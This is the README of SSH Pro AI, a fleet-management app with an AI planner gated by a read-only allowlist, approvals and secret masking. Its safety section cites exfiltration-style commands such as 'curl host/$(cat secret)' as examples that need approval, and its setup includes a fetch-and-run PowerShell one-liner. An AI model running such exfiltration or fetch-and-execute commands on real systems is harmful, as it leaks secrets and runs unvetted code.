<div align="center">

<img src="web/icon.png" width="96" alt="SSH Pro AI icon">

# SSH Pro AI

**Your whole Linux server fleet in one Windows app: real SSH terminals, parallel commands,
and an AI ops assistant that plans the work while *you* stay in control.**

[![Tests](https://github.com/souvik-das-tech/ssh-pro-ai/actions/workflows/tests.yml/badge.svg)](https://github.com/souvik-das-tech/ssh-pro-ai/actions/workflows/tests.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-green.svg)](LICENSE)
![Built with Rust](https://img.shields.io/badge/built%20with-Rust-B7410E.svg)
![Platform: Windows, Ubuntu, Docker](https://img.shields.io/badge/platform-Windows%20%7C%20Ubuntu%20%7C%20Docker-0078D6.svg)

</div>

---

> *"Check free disk space on every server."*
> *"Which servers don't have PHP? Show me a table."*
> *"There's a new Node.js security patch. Update it everywhere Node is installed."*
> *"Build this project, upload it to /var/www/app and restart it with pm2."*

Type that, and SSH Pro AI works out the commands for each server, runs the safe read-only ones on
all of them in parallel, **asks you before anything that changes a server**, and answers with a
clean table.

## Why SSH Pro AI?

Managing 5, 20 or 50 servers usually means juggling PuTTY windows, copy-pasting the same command
again and again, and keeping notes on which box runs what. SSH Pro AI puts every server in one
window and lets an AI do the repetitive part without ever handing it the keys.

- 🖥️ **All servers in one place**: folders, tags, pins, online status and OS at a glance.
- ⌨️ **Real terminals**: xterm.js tabs, tiled view, and **broadcast typing** (type once, send to
  many terminals).
- ⚡ **Parallel commands**: run one command on a whole folder or the whole fleet at once
  (**Direct** mode, no AI needed).
- 🤖 **AI ops chat**: plain-language requests in English, Banglish or Hinglish, answered with a
  per-server table. The AI can also search the web for CVEs, release notes and latest versions.
- 🧠 **Bring your own AI**: AGY, **Claude Code CLI**, **Codex CLI**, **Gemini CLI**, any command,
  or an API key for **Claude**, **OpenAI** (and any OpenAI-compatible server such as Ollama,
  OpenRouter, Groq), or **Gemini**. Mix them and switch any time, or let
  **⚡ Auto** pick a fast model for quick checks and a smart one for troubleshooting, security
  and changes.
- 🛡️ **Safe by design**: an allowlist decides what counts as read-only. Everything else waits for
  your approval and rolls out **canary-first** (one server, then the rest).
- 🔐 **Secrets never leave your PC**: SSH keys and passwords are encrypted with Windows DPAPI.
  The AI only sees server names, folders, tags, user and OS: **never IPs, passwords or keys**.
  Keys, passwords, tokens and IP addresses that show up in command output are masked before the AI sees
  them. [What is masked, and what is not](SECURITY.md#ip-address-masking).
- 🔁 **Server to server**: copy data or stream a database dump from one server into another,
  checked on both sides, with nothing stored on your PC.
- 📦 **Uploads and downloads**: send a file or folder from your PC to many servers (folders travel
  as one archive), or pull backups down into Downloads.
- 🧾 **Audit log**: every prompt, command, server and result is recorded.
- 💾 **Backup and restore**: move your whole server list to another PC in one file.
- 🌗 **Light and dark mode**, and a sidebar that folds into a slim rail.
- 🪶 **Small and native**: one ~13 MB Rust app; the installer is about 6 MB.

## Install

Download **`SSH-Pro-AI-Setup-<version>.exe`** and run it. It installs for your Windows user (no
admin rights needed), adds Start menu and desktop shortcuts, and can be removed from
**Settings > Apps**. If the PC lacks the Microsoft Edge WebView2 Runtime (it ships with
Windows 11), the setup installs it. Installing a newer setup updates the app in place.

The setup is not code-signed yet, so the first time Windows SmartScreen may show "Windows
protected your PC": choose **More info > Run anyway**.

Open **SSH Pro AI** and add your first server with **Add server**. SSH, terminals and Direct mode
work right away; only the AI chat needs the AGY CLI.

### Ubuntu / Debian

Download **`ssh-pro-ai_<version>_amd64.deb`** (or build it yourself, see below) and install it:

```bash
sudo apt install ./ssh-pro-ai_0.2.0_amd64.deb
sshpro            # starts the app and opens it in Chrome / Chromium (app window) or your default browser
```

Linux has no native window: `sshpro` runs the backend on 127.0.0.1 and opens the UI in your
browser, with a random token per start. Your servers are stored in `~/.local/share/ssh-pro-ai`
and the SSH keys and passwords in it are encrypted with AES-256-GCM. The key is created on first
use in `secret.key` (mode 0600) in that folder, or taken from `SSHPRO_SECRET_KEY` (64 hex
characters, `openssl rand -hex 32`). Anyone who can read both the database and the key can read
the secrets, so keep backups of them apart. "Local" AI steps (build, find a file) run in bash on
that computer.

To run it as an always-on service on a server instead (reach it from other computers):

```bash
sudoedit /etc/default/sshpro      # set SSHPRO_TOKEN (openssl rand -base64 24)
sudo systemctl enable --now sshpro
# then open http://<server-ip>:8080 and sign in with the token
```

### Docker

Run it on any machine with Docker and use it from a browser through the machine's IP and port:

```bash
docker run -d --name sshpro --restart unless-stopped \
  -p 8080:8080 \
  -e SSHPRO_TOKEN="$(openssl rand -base64 24)" \
  -v sshpro-data:/data \
  ghcr.io/souvik-das-tech/ssh-pro-ai:latest        # or build it: docker build -t sshpro .
```

Open **`http://<host-ip>:8080`** and sign in with the token (the browser remembers it). With
`docker compose up -d` (see [docker-compose.yml](docker-compose.yml)) put `SSHPRO_TOKEN=...` in a
`.env` file first. Without `SSHPRO_TOKEN` a random token is generated and printed in
`docker logs sshpro` on every start.

| Variable | Meaning | Default |
|---|---|---|
| `SSHPRO_TOKEN` | access token for the web UI and API (at least 12 characters) | random per start |
| `SSHPRO_PORT` / `SSHPRO_HOST` | listen port / address | `8080` / `0.0.0.0` |
| `SSHPRO_SECRET_KEY` | key for the saved SSH secrets (64 hex chars) | generated in `/data/secret.key` |
| `SSHPRO_DATA_DIR` | data folder (mount a volume here) | `/data` |

Things to know when it is reachable over the network:

- **Anyone with the token controls every server in the list.** The connection is plain HTTP, so
  expose it only on a trusted network or VPN, or put it behind a reverse proxy with HTTPS (Caddy,
  nginx, Traefik; WebSockets must be passed through). Use `-p 127.0.0.1:8080:8080` to publish it
  to the host only.
- For better protection of the saved SSH secrets, give the container `SSHPRO_SECRET_KEY` instead
  of keeping the key in the data volume.
- "This PC" in the UI means the container: uploads and downloads use its filesystem (`/data`
  is the only part that survives). Backups are downloaded through the browser as usual.
- The **AI chat** needs the AGY CLI, which is not in the image. Terminals, Direct mode and the
  MCP server work without it. To use the chat, mount an `agy` binary you have signed in with
  (`-v ~/.local/bin/agy:/usr/local/bin/agy:ro -v ~/.gemini:/home/sshpro/.gemini`).

### Connect an AI

SSH Pro AI needs one AI brain for the chat; everything else (servers, terminals, Direct mode,
MCP) works without. Click the ✨ button next to the model picker (**AI providers**), fill in a key
or path, press **Test**, then pick a model from the list. You can connect several and mix them,
also in **⚡ Auto** (fast model for quick checks, smart model for the hard ones).

| Provider | What you need | Notes |
|---|---|---|
| **Claude API** | API key (or `ANTHROPIC_API_KEY`) | live model list |
| **OpenAI API / compatible** | API key (or `OPENAI_API_KEY`); a **base URL** for Ollama `http://localhost:11434/v1`, OpenRouter, Groq, DeepSeek, LM Studio, vLLM | key optional for local servers |
| **OpenRouter** | API key from openrouter.ai/keys (or `OPENROUTER_API_KEY`) | one key, hundreds of models; names like `anthropic/claude-sonnet-4.5` |
| **Ollama (local)** | [Ollama](https://ollama.com) running, with a model pulled, e.g. `ollama pull qwen2.5:14b` | found automatically, no key, nothing leaves your machine |
| **LM Studio / llama.cpp / vLLM (local)** | their local server running (LM Studio: Start Server, port 1234; llama.cpp: set the address to `http://127.0.0.1:8080/v1`) | no key; set the model's context to 16k tokens or more |
| **Gemini API** | API key (or `GEMINI_API_KEY`) | free tier in Google AI Studio |
| **Claude Code CLI** | `claude` installed and logged in | tools are switched off, it only plans |
| **Codex CLI** | `codex` installed and logged in | run read-only |
| **Gemini CLI** | `gemini` installed and logged in | |
| **Custom command** | any command that reads the prompt on stdin and prints the answer, e.g. `ollama run llama3.1` | `{model}` is replaced by the model name |
| **AGY CLI** | see below | also searches the web |

**Local models.** If Ollama is running, SSH Pro AI finds it by itself (at `127.0.0.1:11434`, or
`OLLAMA_HOST`; inside Docker at `host.docker.internal`) and lists the models you pulled, with
sizes. Pick one and use it like any other AI; the chat then works offline and no server name or
output leaves the machine. Tips: the instructions are long, so use a model of about 7B parameters
or more that follows instructions and JSON well (Qwen 2.5 14B, Llama 3.1 8B / 3.3 70B,
Mistral Small); tiny models plan badly. SSH Pro AI asks Ollama for a 16k context window itself;
for LM Studio and llama.cpp set it in their settings. The first answer is slow while the model
loads (the app waits up to 15 minutes). Local models cannot search the web.

How it stays safe: the AI never runs anything. It only returns a plan, and the app runs it through
the same allowlist, approval and canary rules whatever provider is used. What a provider sees is the
same as with AGY: server names, folders, tags, user, OS, and command output with secrets and IP addresses masked, but
**sent to the provider you chose** (an API or cloud CLI), so pick a local model (Ollama) if that must
stay in-house. API keys are stored encrypted (DPAPI on Windows, AES-GCM on Linux) and are never
shown again. In Docker, pass `-e ANTHROPIC_API_KEY=... -e OPENAI_API_KEY=... -e GEMINI_API_KEY=...`.
Only AGY can search the web for CVEs and release notes; API providers answer from their own knowledge.

### Enable the AI chat with AGY (optional)

The AI runs through the **AGY (Antigravity) CLI** installed on your own PC, so nothing needs to
be installed on your servers.

```powershell
irm https://antigravity.google/install.ps1 | iex
# or
winget install Google.AntigravityCLI
```

Then run `agy` once in a terminal, sign in, and restart SSH Pro AI.
Guide: <https://docs.flutter.dev/ai/antigravity-cli>

AGY only plans: in headless mode its own tools are auto-denied, so the app stays the only thing
that runs commands.

### Pick a model

Pick a model from the dropdown in the chat toolbar and switch whenever you like (a switch starts a
new chat). The list comes live from `agy models`, so new models show up without an app update.

**⚡ Auto** picks the model per request, locally and instantly (no extra AI call). Quick checks
and chat ("disk space koto?", "node version") go to the **Fast** model. Troubleshooting ("502
keno?"), security/CVE questions, installs, deploys, config changes and long requests go to the
**Smart** model. Pick both models next to the dropdown; by default the model you used before
becomes Smart, and the fastest Gemini Flash becomes Fast. A chat that needed the Smart model
stays on it, and if the Fast model fails a round, the Smart model takes that round over with the
chat so far. The status line shows which model is working and why.

## How the AI works

```
 You: "update Node.js where it's installed"
        │
        ▼
 ┌──────────────┐  server list (names, folders, tags, OS; no IPs, no secrets)
 │   AGY CLI    │◄──────────────────────────────────────────────┐
 │  (planner)   │   outputs with secrets masked                 │
 └──────┬───────┘                                               │
        │ JSON plan: steps, risk, rollout                       │
        ▼                                                       │
 ┌──────────────┐  read-only?  ──yes──► run on all servers now  │
 │ Safety check │                                               │
 │ (allowlist)  │  may change? ──────► ask you → canary → rest  │
 └──────────────┘                              │                │
                                               ▼                │
                              outputs from every server ────────┘
                                               │
                                               ▼
                                 answer + per-server table
```

1. Your message and a **redacted** server list go to the AGY CLI.
2. The AI replies with a JSON plan: which servers, which commands, how risky.
3. SSH Pro AI checks every command against its own **read-only allowlist**. It never trusts the
   AI's own risk label on its own.
4. Read-only steps run immediately in parallel. Anything else (install, restart, delete, upload,
   local commands, server-to-server copies) is shown to you first and needs **Approve**.
5. Results go back to the AI for analysis (up to 10 rounds), and you get a summary and a table.
   Servers with the same output are grouped and long output is cut to its start and end, so a
   big fleet costs few tokens.

**Nothing changes without your OK.** A step runs at once only if the app's own allowlist says it
just reads, whatever risk the AI claims. Tools that look harmless but can write or run things
(`sed 's/x/y/w file'`, `sort -o`, `curl -o`, `awk 'print > f'`, `env rm`, `git branch -D`,
`systemctl --failed restart x` …) need approval. So do network commands that could carry server
data out (`curl host/$(cat secret)`, data piped into `openssl s_client`). Before output goes to
the AI, private keys, passwords, tokens and password hashes are replaced with `[REDACTED]`, and IP
addresses with numbered placeholders such as `[IP_1]`. The AI chat on your screen shows the same
placeholders. Direct commands, terminals and the audit log still show the full output. See
[IP address masking](SECURITY.md#ip-address-masking) for its limits.

## Use it as an MCP server

SSH Pro AI also runs as an [MCP](https://modelcontextprotocol.io) server over stdio, so any MCP client
(Antigravity, Claude Desktop, Cursor, VS Code) can manage your fleet with the servers you already saved.
Passwords and keys stay encrypted and are never sent to the client.

**No AI setup needed here.** In MCP mode the client's own model does the thinking (Claude in Claude
Desktop, Gemini in Antigravity, ...) and uses that client's account and tokens. SSH Pro AI only
provides the tools, so the **AI setup** (AGY, API keys, local models) is for the app's own chat and
is not used by `--mcp`.

```json
{
  "mcpServers": {
    "ssh-pro-ai": { "command": "C:\\Program Files\\SSH Pro AI\\sshpro.exe", "args": ["--mcp"] }
  }
}
```

Tools: `list_servers`, `probe_servers`, `check_safety`, `run_readonly`, `run_change`, `upload_file`,
`download_file`, `copy_between_servers`, `pipe_between_servers`, `get_audit`. Read-only commands run
directly; changes go through the same safety checks, host key pinning, secret masking and audit log as the app.

## Working on your PC too

The AI can also plan steps on the Windows PC running the app:

- **Local PowerShell**: find a file, `git status`, `npm run build`, pack a folder.
- **Upload**: local file or folder → servers over SFTP. A folder is packed into one `.tar.gz`,
  sent in one transfer, unpacked on the server, and the archive is removed on both sides.
- **Download**: server file or folder → this PC (Downloads by default, one subfolder per server).
  Existing files are never overwritten: a copy becomes `name (2).sql.gz`. For root-owned files the
  AI first copies them to `/tmp` with `sudo`, then cleans up.

Read-only local checks (`Get-ChildItem`, `git status`, `node -v`) run at once. Every other local
command, upload and download needs your approval.

See [docs/DEPLOYMENT.md](docs/DEPLOYMENT.md) for every setting, running as a service, reverse
proxy setup and the security notes for network use.

## Your data

| What | Where |
|---|---|
| Servers, audit log (kept 5 days), chat history | `%LOCALAPPDATA%\SSH-Pro-AI\sshpro.sqlite3` |
| Logs | `%LOCALAPPDATA%\SSH-Pro-AI\logs\` |
| Chosen AI model, Auto models, light/dark | `%LOCALAPPDATA%\SSH-Pro-AI\settings.json` |

Passwords, private keys, key passphrases and sudo passwords are encrypted with **Windows DPAPI**,
so they can only be decrypted by your Windows user on this PC (on Ubuntu / Docker: AES-256-GCM,
see above). Uninstalling the app keeps this
folder. Data from the earlier Python version of SSH Pro AI opens as it is.

### Backup and restore

Because DPAPI is tied to your Windows account (and the Linux key is tied to its `secret.key`),
copying the database file to another computer loses all credentials. Use **Backup** in the sidebar instead. It exports a `.sshpro` file with all servers
and their credentials **in plain text**, so treat it like the keys themselves. Restoring it (on
any PC) adds the servers and skips ones already present (same host, port and user). Nothing is
overwritten or deleted.

### Import from Termix

Put a Termix export named `ssh.sqlite` next to `sshpro.exe` and it is imported on first start,
or use **Import** in the sidebar. That file contains plain-text secrets and is git-ignored.

## Configuration

| Environment variable | Purpose |
|---|---|
| `SSHPRO_AGY` | Path to `agy.exe` if it is installed somewhere non-standard |
| `SSHPRO_AGY_MODEL` | Default AI model (the dropdown choice overrides it) |
| `SSHPRO_DATA_DIR` | Use a different data folder (handy for testing) |
| `SSHPRO_LOG` | Log detail, e.g. `debug` (default `info`) |

## Build from source

Requirements: Windows 10/11, [Rust](https://rustup.rs) and a MinGW gcc for the C parts (ring,
SQLite). Building the installer also needs Inno Setup 6.

```bat
winget install BrechtSanders.WinLibs.POSIX.UCRT
winget install JRSoftware.InnoSetup
git clone https://github.com/souvik-das-tech/ssh-pro-ai.git
cd ssh-pro-ai
build.cmd        :: -> target\release\sshpro.exe (+ WebView2Loader.dll, keep them together)
installer.cmd    :: -> target\installer\SSH-Pro-AI-Setup-<version>.exe
```

On Ubuntu / Debian: `sudo apt install build-essential pkg-config`, install Rust, then
`cargo build --release` (binary `target/release/sshpro`) or `packaging/linux/build-deb.sh` (a
`.deb`). For Docker: `docker build -t sshpro .`.

`cargo test` runs the test suite: the command safety classifier, secret masking, the database,
backups, the Termix import, folder transfers, the HTTP token guard, and the AI job loop with a
scripted AI, so no real servers or AGY account are needed.

`target\release\sshpro.exe --serve` starts only the backend and prints a URL to open in a
browser, which is handy when working on the UI (`web/`). See
[docs/ARCHITECTURE.md](docs/ARCHITECTURE.md) for a tour of the code.

## Roadmap

- [ ] SFTP file manager in the UI
- [ ] SSH port tunnels
- [ ] Scheduled health checks (daily disk/RAM/updates report)
- [ ] Code-signed installer
- [x] Ubuntu / Debian package and Docker image
- [ ] Native Linux window, macOS support
- [ ] Published Docker image on ghcr.io

Ideas and votes welcome in [Issues](https://github.com/souvik-das-tech/ssh-pro-ai/issues).

## Contributing

Pull requests are welcome! Read [CONTRIBUTING.md](CONTRIBUTING.md) to get started, and please
report security problems privately as described in [SECURITY.md](SECURITY.md).

If SSH Pro AI saves you time, **please give it a ⭐**. It helps other people find it.

## License

[MIT](LICENSE) © 2026 Souvik Das. Bundled third-party code is listed in
[THIRD_PARTY_NOTICES.md](THIRD_PARTY_NOTICES.md).

> SSH Pro AI is an independent project and is not affiliated with Google, Antigravity or Termix.
